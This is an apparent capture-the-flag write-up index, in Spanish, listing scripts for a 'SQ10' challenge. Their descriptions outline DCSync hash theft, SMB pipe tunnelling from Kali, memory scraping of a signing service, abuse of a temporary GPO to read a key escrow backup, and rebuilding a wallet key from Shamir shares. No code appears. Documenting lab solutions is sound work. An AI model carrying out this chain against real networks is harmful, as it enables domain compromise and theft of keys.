- [SQ10-Arm-Parent-PoC.ps1](scripts/SQ10-Arm-Parent-PoC.ps1) - programa una ejecución única de la prueba de concepto como SYSTEM.
- [SQ10-Run-Parent-PoC.ps1](scripts/SQ10-Run-Parent-PoC.ps1) - abre temporalmente los puertos del controlador para el retorno de la CA y activa la recuperación.
- [SQ10-Recover-ParentDC.ps1](scripts/SQ10-Recover-ParentDC.ps1) - restaura los servicios originales del controlador y registra el resultado.
- [sq10_parent_transfer.py](scripts/sq10_parent_transfer.py) - transfiere archivos nombrados del controlador padre por SMB.
- [sq10_summit_dcsync_admin.py](scripts/sq10_summit_dcsync_admin.py) - obtiene el hash administrativo de SUMMIT por DCSync y lo graba en archivo privado.
- [sq10_summit_transfer.py](scripts/sq10_summit_transfer.py) - transfiere archivos nombrados en el recurso administrativo de SUMMIT.
- [sq10_pipe_bridge_summit.ps1](scripts/sq10_pipe_bridge_summit.ps1) - sirve el segundo puente por canal SMB en `SUMMIT-DC`.
- [sq10_pipe_bridge_summit_kali.py](scripts/sq10_pipe_bridge_summit_kali.py) - reenvía conexiones locales de Kali por el puente de SUMMIT.
- [sq10_kms_mirror.py](scripts/sq10_kms_mirror.py) - guarda la respuesta del espejo de la KMS en archivo privado.
- [sq10_signer_pager.sh](scripts/sq10_signer_pager.sh) - recolecta el fragmento de memoria del servicio de firma por el paginador.
- [sq10_escrow_sql.py](scripts/sq10_escrow_sql.py) - prepara la lectura del backup en SQL, recupera el fragmento y verifica la limpieza.
- [SQ10-Escrow-OneTime.ps1](scripts/SQ10-Escrow-OneTime.ps1) - localiza y copia el backup de KeyEscrow para lectura temporaria por SQL.
- [SQ10-Escrow-GPO-Deploy.ps1](scripts/SQ10-Escrow-GPO-Deploy.ps1) - crea la GPO temporaria aplicada solo a la computadora SQL.
- [SQ10-Escrow-GPO-Cleanup.ps1](scripts/SQ10-Escrow-GPO-Cleanup.ps1) - cambia la tarea de la GPO por una limpieza ejecutada como SYSTEM.
- [SQ10-Escrow-GPO-Rollback.ps1](scripts/SQ10-Escrow-GPO-Rollback.ps1) - restaura el vínculo original y elimina la GPO temporaria.
- [sq10_shamir_gf256.py](scripts/sq10_shamir_gf256.py) - implementa la interpolación de las partes Shamir en GF(256).
- [sq10_reconstruct_wallet.py](scripts/sq10_reconstruct_wallet.py) - reconstruye la clave de la cartera a partir de tres fragmentos privados.
- [sq10_wallet_post_from_signer.py](scripts/sq10_wallet_post_from_signer.py) - envía la clave a la cartera por SSH y guarda la respuesta en archivo privado.

[Volver a las Side Quests de 2026](README.md)
